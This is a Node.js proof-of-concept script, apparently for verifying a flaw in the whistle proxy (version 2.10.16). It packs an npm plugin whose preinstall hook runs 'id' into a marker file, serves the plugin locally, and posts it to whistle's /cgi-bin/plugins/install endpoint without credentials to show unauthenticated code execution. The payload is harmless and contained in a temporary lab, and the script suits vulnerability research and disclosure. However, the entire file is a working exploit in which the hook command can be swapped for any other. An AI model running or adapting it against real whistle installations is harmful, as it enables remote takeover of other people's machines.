import { spawn, spawnSync } from "node:child_process";
import { createServer } from "node:http";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { networkInterfaces, tmpdir } from "node:os";
import { join } from "node:path";

const packageDir = process.env.WHISTLE_DIR;
const entry = packageDir ? join(packageDir, "bin/whistle.js") : "";
if (!entry || !existsSync(entry)) {
  console.error("Set WHISTLE_DIR to an install containing whistle@2.10.16");
  process.exit(1);
}

const hostAddress =
  Object.values(networkInterfaces())
    .flat()
    .find((entry) => entry && entry.family === "IPv4" && !entry.internal)?.address ?? "127.0.0.1";
const lab = mkdtempSync(join(tmpdir(), "whistle-plugin-rce-"));
const marker = join(lab, "marker.txt");
const dataDir = join(lab, "data");
const pluginDir = join(lab, "plugin");
const pluginPort = 33110;
const webPort = 33111;
const proxyPort = 33112;

mkdirSync(pluginDir, { recursive: true });
writeFileSync(
  join(pluginDir, "package.json"),
  JSON.stringify({
    name: "whistle.pwnproof",
    version: "1.0.0",
    scripts: {
      preinstall: `id > ${marker} && printf WHISTLE_PLUGIN_RCE >> ${marker}`,
    },
  }),
);
const pack = spawnSync("npm", ["pack", "--silent", "--pack-destination", lab], {
  cwd: pluginDir,
  encoding: "utf8",
});
if (pack.status !== 0) throw new Error(`npm pack failed: ${pack.stderr}`);
const tarball = pack.stdout.trim().split("\n").at(-1);

const pluginServer = createServer((request, response) => {
  if (request.url !== `/${tarball}`) {
    response.statusCode = 404;
    response.end();
    return;
  }
  const data = readFileSync(join(lab, tarball));
  response.setHeader("Content-Type", "application/gzip");
  response.setHeader("Content-Length", data.length);
  response.end(data);
});
await new Promise((resolve) => pluginServer.listen(pluginPort, "127.0.0.1", resolve));

const server = spawn(
  process.execPath,
  [
    entry,
    "run",
    "-p",
    String(proxyPort),
    "-P",
    String(webPort),
    "-n",
    "admin",
    "-w",
    "s3cret",
    "-D",
    dataDir,
  ],
  { cwd: packageDir, stdio: ["ignore", "pipe", "pipe"], detached: true },
);

try {
  const deadline = Date.now() + 30000;
  let unauthStatus = 0;
  while (Date.now() < deadline) {
    try {
      const response = await fetch(`http://${hostAddress}:${webPort}/`, {
        signal: AbortSignal.timeout(1000),
      });
      unauthStatus = response.status;
      if (response.status === 401) break;
    } catch {
      await new Promise((resolve) => setTimeout(resolve, 250));
    }
  }
  const authResponse = await fetch(`http://${hostAddress}:${webPort}/`, {
    headers: { Authorization: `Basic ${Buffer.from("admin:s3cret").toString("base64")}` },
  });
  const markerBefore = existsSync(marker) ? readFileSync(marker, "utf8") : "ABSENT";
  const install = await fetch(`http://${hostAddress}:${webPort}/cgi-bin/plugins/install`, {
    method: "POST",
    headers: { "Content-Type": "application/x-www-form-urlencoded" },
    body: new URLSearchParams({
      plugins: `http://127.0.0.1:${pluginPort}/${tarball}`,
    }),
  });
  const installBody = await install.text();
  const markerDeadline = Date.now() + 30000;
  while (Date.now() < markerDeadline && !existsSync(marker)) {
    await new Promise((resolve) => setTimeout(resolve, 250));
  }
  console.log(`listener=${hostAddress}:${webPort}`);
  console.log(`unauthUiStatus=${unauthStatus}`);
  console.log(`authUiStatus=${authResponse.status}`);
  console.log(`markerBefore=${markerBefore}`);
  console.log(`installStatus=${install.status} installBody=${installBody}`);
  console.log(`markerAfter=${existsSync(marker) ? readFileSync(marker, "utf8") : "ABSENT"}`);
} finally {
  try {
    process.kill(-server.pid, "SIGTERM");
  } catch {}
  await new Promise((resolve) => {
    const timer = setTimeout(resolve, 3000);
    server.once("exit", () => {
      clearTimeout(timer);
      resolve();
    });
  });
  pluginServer.close();
  rmSync(lab, { recursive: true, force: true });
}
